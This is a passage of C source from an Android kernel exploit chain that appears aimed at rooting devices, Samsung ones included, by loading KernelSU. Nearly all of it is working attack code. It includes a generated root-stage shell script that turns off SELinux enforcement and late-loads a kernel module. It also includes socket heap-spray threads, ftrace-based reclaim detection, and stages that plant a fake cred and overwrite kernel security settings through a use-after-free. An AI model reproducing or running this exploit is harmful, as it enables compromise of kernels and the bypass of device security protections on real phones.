        "  echo '[ksu] ksud missing'; echo KSU_MISSING; exit 1\n"
        "fi\n"
        "KSIZE=$(stat -c %s \"$KSUD\" 2>/dev/null)\n"
        "echo \"[ksu] ksud=$KSUD size=$KSIZE\"\n"
        /* A truncated or half-written download must never be exec'ed: the
         * app validates the release hash, this is the last cheap check.
         * Both builds are ~5 MB; anything much smaller is not a ksud. */
        "if [ \"${KSIZE:-0}\" -lt 1000000 ]; then\n"
        "  echo '[ksu] ksud too small'; echo KSU_MISSING; exit 1\n"
        "fi\n"
        /* The patched upstream build renames /data/local/tmp/.ksud-stage onto
         * /data/adb/ksud before loading the module, because it cannot write
         * there once the module changes its context.  Copy on every run (the
         * rename consumes it); the diabl0w build ignores the file. */
        "cp -f \"$KSUD\" /data/local/tmp/.ksud-stage 2>/dev/null && "
        "chmod 755 /data/local/tmp/.ksud-stage\n"
        /* late-load registers the module asynchronously; probe with a
         * settle delay like the reference does. */
        "live() { sleep 1; grep -qi kernelsu /proc/modules 2>/dev/null "
        "&& echo yes || echo no; }\n"
        "LIVE=$(live)\n"
        "echo \"[ksu] live_initial=$LIVE\"\n"
        "if [ \"$LIVE\" = yes ]; then\n"
        "  echo '[ksu] already_live'; echo KSU_LOADED; exit 0\n"
        "fi\n"
        /* If the C-side bind mount worked, /system/bin/logcat IS ksud
         * (KDP-safe path).  Real logcat never prints ksud/KernelSU, and
         * both published builds print their own version banner. */
        "if /system/bin/logcat --version 2>/dev/null | "
        "grep -qiE 'ksud|kernelsu|samsung-v'; then\n"
        "  echo '[ksu] bind mount active, exec via logcat path'\n"
        "  /system/bin/logcat late-load --allow-shell --kmi \"$KMI\" "
        "--package-name \"$PKG\"\n"
        "  RC=$?\n"
        "else\n"
        "  echo '[ksu] no bind mount; direct exec (KDP may kill)'\n"
        "  \"$KSUD\" late-load --allow-shell --kmi \"$KMI\" "
        "--package-name \"$PKG\"\n"
        "  RC=$?\n"
        "fi\n"
        "echo \"[ksu] late-load rc=$RC\"\n"
        "i=0\n"
        "while [ $i -lt 50 ]; do\n"
        "  grep -q '^kernelsu ' /proc/modules && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if grep -q '^kernelsu ' /proc/modules; then\n"
        "  echo '[ksu] module live'; echo KSU_LOADED\n"
        "else\n"
        "  echo '[ksu] module NOT live'; echo KSU_MISSING\n"
        "fi\n"
        /* Evidence that must survive a panic: the module's klog (KDP/RKP
         * detection, hook installation) is only in dmesg. */
        "dmesg | tail -n 4000 > /data/local/tmp/w/dmesg_after_load.log "
        "2>&1\n"
        "echo \"[ksu] enf=$(getenforce)\"\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
        return;
    (void)!write(fd, script_head, sizeof(script_head) - 1);
    (void)!write(fd, g_cfg.samsung_package,
                 strlen(g_cfg.samsung_package));
    (void)!write(fd, "'\nKMI=", 6);
    (void)!write(fd, g_cfg.ksu_kmi, strlen(g_cfg.ksu_kmi));
    (void)!write(fd, "\n", 1);
    write_runtime_env(fd);
    (void)!write(fd, script_tail, sizeof(script_tail) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

/*
 * Manager packages the generic late-load stage prefers, in priority order.
 * Keep in sync with the PKGS assignment in write_ksu_script().
 */
static const char *const KSU_MANAGER_PACKAGES[] = {
    "me.weishu.kernelsu",
    "com.rifsxd.ksunext",
    "com.sukisu.ultra",
    "com.resukisu.resukisu", /* ReSukiSU, renamed to BakaSU */
    NULL
};

/*
 * Resolve the first installed manager's ksud while the process is still the
 * launching shell user.  The fake-cred worker wakes with a negative real uid
 * (the high half of a kernel pointer), so pm cannot run there and /data/app
 * cannot be listed; baking the answer into the stage script is what lets a
 * manager be found at all.
 *
 * Returns 1 and fills the buffers on success.
 */
static int resolve_ksu_manager(char *pkg, size_t pkg_len,
                               char *ksud, size_t ksud_len,
                               char *apk, size_t apk_len)
{
    char cmd[192];
    char line[512];

    for (int i = 0; KSU_MANAGER_PACKAGES[i]; i++)
    {
        snprintf(cmd, sizeof(cmd),
                 "/system/bin/cmd package path %s 2>/dev/null",
                 KSU_MANAGER_PACKAGES[i]);
        FILE *fp = popen(cmd, "r");
        if (!fp)
            continue;
        line[0] = '\0';
        (void)!fgets(line, sizeof(line), fp);
        pclose(fp);
        char *nl = strchr(line, '\n');
        if (nl)
            *nl = '\0';
        char *path = strchr(line, ':');
        path = path ? path + 1 : line;
        if (!*path)
            continue;

        char dir[512];
        snprintf(dir, sizeof(dir), "%s", path);
        char *slash = strrchr(dir, '/');
        if (!slash)
            continue;
        *slash = '\0';

        char lib[512];
        snprintf(lib, sizeof(lib), "%s/lib/arm64/libksud.so", dir);
        if (access(lib, X_OK) != 0)
        {
            snprintf(lib, sizeof(lib), "%s/lib/arm64-v8a/libksud.so", dir);
            if (access(lib, X_OK) != 0)
                continue;
        }
        snprintf(pkg, pkg_len, "%s", KSU_MANAGER_PACKAGES[i]);
        snprintf(ksud, ksud_len, "%s", lib);
        snprintf(apk, apk_len, "%s", path);
        return 1;
    }
    return 0;
}

/* GhostLock's final stage, reduced to its root-child handoff. */
static void write_ksu_script(void)
{
    if (g_samsung_stage)
    {
        write_ksu_script_samsung();
        return;
    }

    static const char script_head[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] start uid=$(id -u) selinux=$(getenforce)\"\n"
        "grep -E '^(Cap|Seccomp)' /proc/self/status\n"
        /* Try upstream KernelSU, KernelSU-Next, SukiSU Ultra and
         * ReSukiSU/BakaSU first.  BakaSU kept the ReSukiSU package name. */
        "PKGS='me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra "
        "com.resukisu.resukisu'\n";
    static const char script_tail[] =
        "KSUD=${KSUD:-}\n"
        "PKG=${PKG:-}\n"
        "APK=${APK:-}\n"
        "lib_for() {\n"
        "  d=$(dirname \"$1\")\n"
        "  for c in \"$d/lib/arm64/libksud.so\" "
        "\"$d/lib/arm64-v8a/libksud.so\"; do\n"
        "    if [ -x \"$c\" ]; then echo \"$c\"; return 0; fi\n"
        "  done\n"
        /* Repackagers may rename libksud.so.  ksud is a large executable
         * and is the only native lib containing the late-load marker. */
        "  [ -d \"$d/lib/arm64\" ] || return 1\n"
        "  for c in $(find \"$d/lib/arm64\" -name '*.so' -size +2M "
        "2>/dev/null); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    grep -aq 'late-load' \"$c\" 2>/dev/null || continue\n"
        "    grep -aq 'uapi' \"$c\" 2>/dev/null || continue\n"
        "    echo \"$c\"; return 0\n"
        "  done\n"
        "  return 1\n"
        "}\n"
        "for p in $PKGS; do\n"
        "  a=$(pm path \"$p\" 2>/dev/null | head -n1 | cut -d: -f2)\n"
        "  [ -n \"$a\" ] || continue\n"
        "  [ -n \"$APK\" ] || { APK=\"$a\"; PKG=\"$p\"; }\n"
        "  c=$(lib_for \"$a\") && { KSUD=\"$c\"; PKG=\"$p\"; APK=\"$a\"; "
        "break; }\n"
        "done\n"
        /* Repackaged managers (e.g. spoofed KernelSU-Next or SukiSU) can
         * use any package name, and pm is not always usable from this
         * context.  As uid 0 we can read /data/app directly, so scan for
         * libksud.so and derive the package from its install dir.  Prefer
         * a manager installed for user 0 over one in another user. */
        "if [ -z \"$KSUD\" ]; then\n"
        "  for c in $(find /data/app -name libksud.so 2>/dev/null | "
        "grep '/lib/arm64'); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    d=$(dirname \"$(dirname \"$(dirname \"$c\")\")\")\n"
        "    b=$(basename \"$d\"); p=${b%%-*}\n"
        "    if [ -z \"$KSUD\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"\n"
        "    fi\n"
        "    if [ -d \"/data/user/0/$p\" ] || "
        "[ -d \"/data/user_de/0/$p\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"; break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        /* Same scan, but for repackagers that renamed the ksud library. */
        "if [ -z \"$KSUD\" ]; then\n"
        "  for c in $(find /data/app -path '*/lib/arm64/*.so' "
        "-size +2M 2>/dev/null); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    grep -aq 'late-load' \"$c\" 2>/dev/null || continue\n"
        "    grep -aq 'uapi' \"$c\" 2>/dev/null || continue\n"
        "    d=$(dirname \"$(dirname \"$(dirname \"$c\")\")\")\n"
        "    b=$(basename \"$d\"); p=${b%%-*}\n"
        "    if [ -z \"$KSUD\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"\n"
        "    fi\n"
        "    if [ -d \"/data/user/0/$p\" ] || "
        "[ -d \"/data/user_de/0/$p\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"; break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        /* pm fallback for environments where the direct scan is denied. */
        "if [ -z \"$KSUD\" ]; then\n"
        "  for line in $(pm list packages --user 0 -f 2>/dev/null); do\n"
        "    a=${line#package:}; a=${a%=*}\n"
        "    c=$(lib_for \"$a\") || continue\n"
        "    KSUD=\"$c\"; APK=\"$a\"; PKG=${line##*=}\n"
        "    break\n"
        "  done\n"
        "fi\n"
        /* Some installs keep native libs compressed inside the APK. */
        "if [ -z \"$KSUD\" ] && [ -n \"$APK\" ] && "
        "command -v unzip >/dev/null 2>&1; then\n"
        "  for e in lib/arm64-v8a/libksud.so lib/arm64/libksud.so; do\n"
        "    unzip -p \"$APK\" \"$e\" > /data/local/tmp/libksud.so 2>/dev/null\n"
        "    if [ -s /data/local/tmp/libksud.so ]; then\n"
        "      chmod 755 /data/local/tmp/libksud.so\n"
        "      KSUD=/data/local/tmp/libksud.so\n"
        "      break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  for c in /data/local/tmp/ksud /data/adb/ksu/bin/ksud; do\n"
        "    if [ -x \"$c\" ]; then KSUD=\"$c\"; break; fi\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$PKG\" ]; then\n"
        "  for p in $PKGS; do\n"
        "    if pm list packages --user 0 2>/dev/null | "
        "grep -qx \"package:$p\"; then PKG=\"$p\"; break; fi\n"
        "  done\n"
        "fi\n"
        "[ -n \"$PKG\" ] || PKG=me.weishu.kernelsu\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  echo \"[ksu] ksud missing (tried: $PKGS, any user-0 package "
        "with libksud.so, /data/local/tmp/ksud, /data/adb/ksu/bin/ksud)\"\n"
        "  echo KSU_MISSING\n"
        "  exit 1\n"
        "fi\n"
        /* Record the path for the app: right after a late load the manager
         * has not installed /system/bin/su yet, and su is what makes
         * /data/adb readable, so probing for ksud afterwards finds nothing.
         * This path was executable from this stage, so it is used as-is. */
        "echo \"$KSUD\" > /data/local/tmp/ksud_path 2>/dev/null\n"
        "KSUVER=$(\"$KSUD\" --version 2>&1 | head -n1)\n"
        "echo \"[ksu] manager=$PKG ksud=$KSUD version=$KSUVER\"\n"
        "loaded() { grep -q '^kernelsu ' /proc/modules; }\n"
        "try_load() {\n"
        "  echo \"[ksu] late-load $*\"\n"
        "  \"$KSUD\" late-load \"$@\" 2>&1\n"
        "  echo \"[ksu] late-load rc=$?\"\n"
        "  loaded && return 0\n"
        "  sleep 0.5\n"
        "  return 1\n"
        "}\n"
        /* A module left over from an earlier run cannot be replaced by
         * init_module (it fails with EEXIST).  Loading is pointless then,
         * and a uapi mismatch is exactly what makes the manager report
         * "not installed", so detect it and tell the user to reboot. */
        "PRELOADED=0\n"
        "loaded && PRELOADED=1\n"
        /* Fork CLIs differ; try the flags each one is most likely to know. */
        "if [ \"$PRELOADED\" = 0 ]; then\n"
        "  try_load --kmi \"$KMI\" --allow-shell --package-name \"$PKG\" || \\\n"
        "  try_load --kmi \"$KMI\" --package-name \"$PKG\" || \\\n"
        "  try_load --allow-shell --package-name \"$PKG\" || \\\n"
        "  try_load --package-name \"$PKG\" || \\\n"
        "  try_load --kmi \"$KMI\" || \\\n"
        "  try_load\n"
        "fi\n"
        "i=0\n"
        "while [ $i -lt 100 ]; do\n"
        "  loaded && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if loaded; then\n"
        /* Compare the manager's own uapi with the loaded module's.  Newer
         * ksud builds expose it via "debug info"; older ones leave it
         * empty and we keep the old behaviour. */
        "  want=$(echo \"$KSUVER\" | "
        "sed -n 's/.*uapi: *\\([0-9][0-9]*\\).*/\\1/p')\n"
        "  got=$(\"$KSUD\" debug info 2>/dev/null | "
        "sed -n 's/^uapi_version: *\\([0-9][0-9]*\\).*/\\1/p')\n"
        "  echo \"[ksu] uapi manager=${want:-?} kernel=${got:-?} "
        "preloaded=$PRELOADED\"\n"
        "  if [ -n \"$want\" ] && [ -n \"$got\" ] && "
        "[ \"$want\" != \"$got\" ]; then\n"
        "    echo \"[ksu] loaded module is incompatible (uapi $got, "
        "manager needs $want); reboot, then run again\"\n"
        "    echo KSU_STALE\n"
        "  else\n"
        "    echo KSU_LOADED\n"
        "  fi\n"
        "else\n"
        "  echo KSU_MISSING\n"
        "fi\n"
        "echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "echo \"[ksu] enforce=$(getenforce)\"\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
        return;
    (void)!write(fd, script_head, sizeof(script_head) - 1);
    (void)!write(fd, "KMI=", 4);
    (void)!write(fd, g_cfg.ksu_kmi, strlen(g_cfg.ksu_kmi));
    (void)!write(fd, "\n", 1);
    {
        char mgr_pkg[96], mgr_ksud[512], mgr_apk[512];
        if (resolve_ksu_manager(mgr_pkg, sizeof(mgr_pkg),
                                mgr_ksud, sizeof(mgr_ksud),
                                mgr_apk, sizeof(mgr_apk)))
        {
            char hint[1200];
            snprintf(hint, sizeof(hint),
                     "KSUD='%s'\nPKG='%s'\nAPK='%s'\n",
                     mgr_ksud, mgr_pkg, mgr_apk);
            (void)!write(fd, hint, strlen(hint));
        }
    }
    write_runtime_env(fd);
    (void)!write(fd, script_tail, sizeof(script_tail) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long V, A, slab_pfn;
    int ok;
    int retry;
};

static const char *plant_mode_name(int mode)
{
    switch (mode)
    {
    case PLANT_ZERO: return "zero";
    case PLANT_PTR: return "ptr";
    case PLANT_FAKE: return "fake";
    case PLANT_SELINUX: return "selinux";
    case PLANT_VRTP: return "vrtp";
    case PLANT_SIGCHK: return "sigchk";
    case PLANT_BLACKLIST: return "blacklist";
    case PLANT_KPTR: return "kptr";
    case PLANT_PERF: return "perf";
    case PLANT_NOTIFY: return "notify";
    default: return "zero";
    }
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);
static void pool_reset(void);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        /* Fresh pool per attempt: the previous attempt's payloads are dead
         * weight the moment its plant ended, and starting a burst inside
         * full queues starves the reclaim (see pool_reset). */
        pool_reset();
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             plant_mode_name(mode), attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
/*
 * Phase 1 pre-fills a small part of the pool before the target execs, which
 * catches a free that happens early.  It must stay small: it consumes the
 * same bounded queue capacity that the phase-2 burst needs at the free.
 */
#define SPRAY_PRE 256
/* Phase-2 send budget per spray thread, spent once the free is observed. */
#define SPRAY_POST 20000
/* How long phase 2 waits for the parent's page_free before giving up. */
#define SPRAY_WINDOW_MS 14000
static _Atomic int g_burst, g_burst2, g_stop_spray;
/* Set by the parent the moment page_free for the victim slab appears in the
 * trace.  The spray holds its queue capacity until this is set and only then
 * spends it, so the budget is still unused when the page becomes available.
 */
static _Atomic int g_free_seen;
/* Spray accounting, logged once per plant: a burst that silently mostly
 * failed (EAGAIN/ENOBUFS) cannot reclaim anything no matter how long it runs. */
static _Atomic long g_send_ok, g_send_err;
/*
 * Two spray pools.  pool_a is the scratch pool until the fake-cred stage
 * lands; its queued skbuffs then hold the page the child's cred points
 * into, so it is pinned for the life of the process.  Every stage after
 * that runs on pool_b, which is released and refilled at each attempt so a
 * burst never starts inside a queue already filled by the previous plant.
 */
static int g_pool_a[SPRAY_SOCKS][2];
static int g_pool_a_n;
static int g_pool_b[SPRAY_SOCKS][2];
static int g_pool_b_n;
static int (*g_pool)[2]; /* active pool for the plant in flight */
static int g_pool_n;
static int g_fake_pinned;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void pool_fill(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

/*
 * Release the spray pool the previous attempt filled and point g_pool at a
 * fresh one.  Closing both ends of every socketpair purges the queued
 * skbuffs and returns their pages to the buddy immediately, so the next
 * burst gets the full sndbuf instead of whatever the last plant left over.
 *
 * The one pool that must never be released is pool_a once g_fake_pinned is
 * set: its queues hold the fake cred page the child's task->cred points
 * into, and freeing a socket that still queues one of those skbuffs frees
 * the page under a live cred.  Before that, pool_a is scratch -- a
 * completed zero stage's rb node was erased from its tree when the child
 * was reaped and nothing else references payload content, so releasing is
 * safe on every path that reaches here (success, retryable exec, spill,
 * held-zombie miss: a missed plant is never reaped, so its stale nodes are
 * never dereferenced).
 */
static void pool_reset(void)
{
    int (*p)[2] = g_fake_pinned ? g_pool_b : g_pool_a;
    int n = g_fake_pinned ? g_pool_b_n : g_pool_a_n;

    for (int i = 0; i < n; i++)
    {
        close(p[i][0]);
        close(p[i][1]);
    }
    if (g_fake_pinned)
    {
        g_pool_b_n = 0;
        g_pool = g_pool_b;
    }
    else
    {
        g_pool_a_n = 0;
        g_pool = g_pool_a;
    }
    g_pool_n = 0;
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}


/*
 * One pass over a trace buffer in time order: report whether the victim pfn
 * was freed, and whether one of our spray threads allocated it *after* that
 * free.  Accepting a page_alloc that precedes the free as a hit is unsafe --
 * the page may still hold live timers, so reaping the zombie would run
 * rb_erase on kernel data and panic.  Ordering the two events inside one
 * scan makes "reclaimed" mean what run_plant needs it to mean.
 */
static int spray_pid_match(int pid)
{
    for (int j = 0; j < SPRAY_THREADS; j++)
        if (pid == atomic_load(&g_spray_tids[j]))
            return 1;
    return 0;
}

/*
 * cover=1 accepts any order 0..3 spray allocation whose order-range covers
 * the victim page v_pfn (multi-page rb_node payload); cover=0 keeps the
 * original exact order/pfn match for the legacy single-page paths.
 */
static void scan_reclaim_cover(const unsigned char *b, size_t n,
                               unsigned long long slab_pfn,
                               unsigned long long v_pfn, int cover,
                               int *free_seen, int *hit)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        unsigned type = u32(b, i - 8) & 0xffff;
        unsigned long long pfn = u64(b, i);
        unsigned order = u32(b, i + 8);
        int pid = (int)u32(b, i - 4);

        if (type == g_t_page_free)
        {
            if (pfn == slab_pfn && order == (unsigned)SLAB_ORDER)
                *free_seen = 1;
            continue;
        }
        if (type != g_t_page_alloc || !*free_seen ||
            !spray_pid_match(pid))
            continue;
        if (cover)
        {
            if (order <= 3 && v_pfn >= pfn &&
                v_pfn < pfn + (1ULL << order))
            {
                *hit = 1;
                return;
            }
        }
        else if (pfn == slab_pfn && order == (unsigned)SLAB_ORDER)
        {
            *hit = 1;
            return;
        }
    }
}

static void scan_reclaim(const unsigned char *b, size_t n,
                         unsigned long long pfn, int *free_seen, int *hit)
{
    scan_reclaim_cover(b, n, pfn, pfn, 0, free_seen, hit);
}

/*
 * Drain every per-CPU raw ring continuously while a plant is racing.
 *
 * The previous code only read trace_pipe_raw after wait_zombie() and the PCP
 * slabinfo wait had finished.  On a busy device those waits can take seconds
 * (see the 3843ms pcp reclaim on the hardware log), while the exec'd image and
 * the spray keep filling the rings.  That loses the evidence in one of two
 * ways, both seen on the 6.1.172 hardware:
 *   - free_seen=0: the victim's mm_page_free is overwritten before it is read,
 *     so phase 2 waits its whole 14s window and bursts long after the page is
 *     gone;
 *   - free_seen=1, hit=0: the reclaim page_alloc is overwritten before the
 *     scanner knows about the free, so a successful reclaim is reported as a
 *     miss and the zombie is never reaped.
 *
 * Draining in the background from trace_start() until the plant ends keeps the
 * free -> reclaim pair together and lets phase 2 start at the first sign of
 * the free instead of a second too late.
 */
struct reclaim_watch
{
    unsigned char *raw;
    unsigned long long pfn;
    unsigned long long v_pfn;
    int cover;
    _Atomic int stop;
    /*
     * Set by the parent when the PCP slabinfo gate confirms the victim's
     * timers were freed.  On these kernels the page can leave through the PCP
     * lists without an mm_page_free that reaches tracefs, so the slab-count
     * drop is the authoritative free signal, not a secondary confirmation.
     */
    _Atomic int force_free;
    _Atomic int free_seen;
    _Atomic int hit;
    long free_ms;
    long start_ms;
};

static void *reclaim_watcher(void *x)
{
    struct reclaim_watch *w = x;
    int free = 0, hit = 0;

    while (!atomic_load(&w->stop) && !atomic_load(&g_stop_spray) && !hit)
    {
        if (atomic_load(&w->force_free) && !free)
        {
            free = 1;
            w->free_ms = now_ms() - w->start_ms;
            atomic_store(&w->free_seen, 1);
            atomic_store(&g_free_seen, 1);
        }
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], w->raw, 32u << 20);

            if (m <= 0)
                continue;
            scan_reclaim_cover(w->raw, (size_t)m, w->pfn, w->v_pfn,
                               w->cover, &free, &hit);
            if (free && !atomic_load(&w->free_seen))
            {
                w->free_ms = now_ms() - w->start_ms;
                atomic_store(&w->free_seen, 1);
                atomic_store(&g_free_seen, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&w->hit, hit);
    return NULL;
}

static void stop_watch(struct reclaim_watch *w, pthread_t th)
{
    atomic_store(&w->stop, 1);
    pthread_join(th, NULL);
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    /* The abort paths set g_stop_spray without ever setting g_burst, so this
     * gate must honour it too; otherwise pthread_join never returns. */
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        sched_yield();
    if (atomic_load(&g_stop_spray))
        return NULL;
    /*
     * MSG_DONTWAIT on every spray write.  The Samsung chain recycles its
     * pool per attempt (pool_reset), but the single-stage paths still
     * retry run_plant on one shared pool, and a full pool must never park
     * a thread inside write() forever -- pthread_join() then never
     * returns and the chain hangs.  A write that would block queues no
     * new skbuff anyway, so EAGAIN drops it without changing the reclaim
     * geometry: the same bytes still land, the same page allocations
     * still happen, they just cannot park a thread.
     */
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        if (send(g_pool[k][0], a->payload, g_spray_len ? g_spray_len : SOCKBUF, MSG_DONTWAIT) > 0)
            atomic_fetch_add(&g_send_ok, 1);
        else
            atomic_fetch_add(&g_send_err, 1);
        w++;
    }
    /*
     * Phase 2 is the reclaim burst, and its timing is the whole trick.
     *
     * The queues hold a finite amount of payload.  An unprivileged process
     * cannot raise net.core.wmem_max, so the pool keeps only a bounded number
     * of skbs (measured on a boot with Android's 212992 default: successful
     * sends stall around 57k, everything after that is EAGAIN).  Sending flat
     * out therefore spends the entire capacity within a few milliseconds,
     * while the victim slab is freed later, inside the child's exec/exit
     * path.  By then every send fails and nothing of ours is allocating, so
     * the page goes elsewhere: that was the hardware miss, `free_seen=1
     * hit=0` with send errors in the millions.
     *
     * So hold the capacity back.  Wait until the parent has seen page_free
     * for the victim slab, then spend the whole remaining budget at full
     * speed.  The free is the only instant at which the page can be taken,
     * and the parent stops the spray (g_stop_spray) as soon as it proves the
     * reclaim, so a hit ends this early.
     */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    {
        long t0 = now_ms();

        while (!atomic_load(&g_free_seen) && !atomic_load(&g_stop_spray) &&
               now_ms() - t0 < SPRAY_WINDOW_MS)
            usleep(200);
        while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
        {
            int k = a->sock_first + (w % a->sock_count);

            if (send(g_pool[k][0], a->payload, g_spray_len ? g_spray_len : SOCKBUF, MSG_DONTWAIT) > 0)
                atomic_fetch_add(&g_send_ok, 1);
            else
                atomic_fetch_add(&g_send_err, 1);
            w++;
        }
    }
    return NULL;
}

static int vendor_conf_enabled(void)
{
    return VR_TP_FUNCS_STATIC || SIG_ENFORCE_STATIC ||
           MODULE_BLACKLIST_STATIC || KPTR_RESTRICT_STATIC ||
           PERF_PARANOID_STATIC || MODULE_NOTIFY_LIST_STATIC;
}

static int strict_plant_mode(int mode)
{
    if (mode == PLANT_PTR || mode == PLANT_SELINUX || mode == PLANT_VRTP ||
        mode == PLANT_SIGCHK || mode == PLANT_BLACKLIST ||
        mode == PLANT_KPTR || mode == PLANT_PERF || mode == PLANT_NOTIFY)
        return 1;
    if (mode == PLANT_ZERO)
        return vendor_conf_enabled();
    return 0;
}

static void plant_reject(pid_t T, int pick_fd, const char *fmt, ...)
{
    int go = -1;
    int st = 0;
    char msg[1024];
    va_list ap;

    if (pick_fd >= 0)
    {
        (void)!write(pick_fd, &go, sizeof(go));
        close(pick_fd);
    }
    if (g_timer_go_w >= 0)
    {
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
    trace_stop();
    waitpid(T, &st, 0);
    va_start(ap, fmt);
    vsnprintf(msg, sizeof(msg), fmt, ap);
    va_end(ap);
    logf("%s", msg);
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS], timers[NTIMERS], kept[NTIMERS];
    unsigned long long slab_base_arr[NTIMERS];
    int slab_cnt[NTIMERS], own[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0, v_pfn = 0;
    unsigned long long V = 0, A = 0, site0 = 0;
    const unsigned long long node_off = TIMER_NODE_OFF;
    long slab_base = -1;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    pthread_t watch_th;
    struct spray_arg args[SPRAY_THREADS];
    struct reclaim_watch watch;
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2], pick_p[2];
    int strict = strict_plant_mode(mode);
    int use_nodes = strict;
    int pick = -1, slab_own = 0, nrec = 0, nkeep = 0, free_seen = 0;
    long n = 0;

    memset(res, 0, sizeof(*res));
    memset(&watch, 0, sizeof(watch));
    pool_fill();
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go) ||
        pipe(pick_p))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    g_defer_arm = (mode == PLANT_PTR);
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T > 0)
        g_last_victim = T;
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        close(pick_p[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        g_pick_r = pick_p[0];
        g_strict_plant = strict;
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    close(pick_p[0]);
    g_timer_go_w = timer_go[1];
    int pick_w = pick_p[1];
    char ch;

    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        if (pick_w >= 0)
            close(pick_w);
        if (g_timer_go_w >= 0)
        {
            close(g_timer_go_w);
            g_timer_go_w = -1;
        }
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
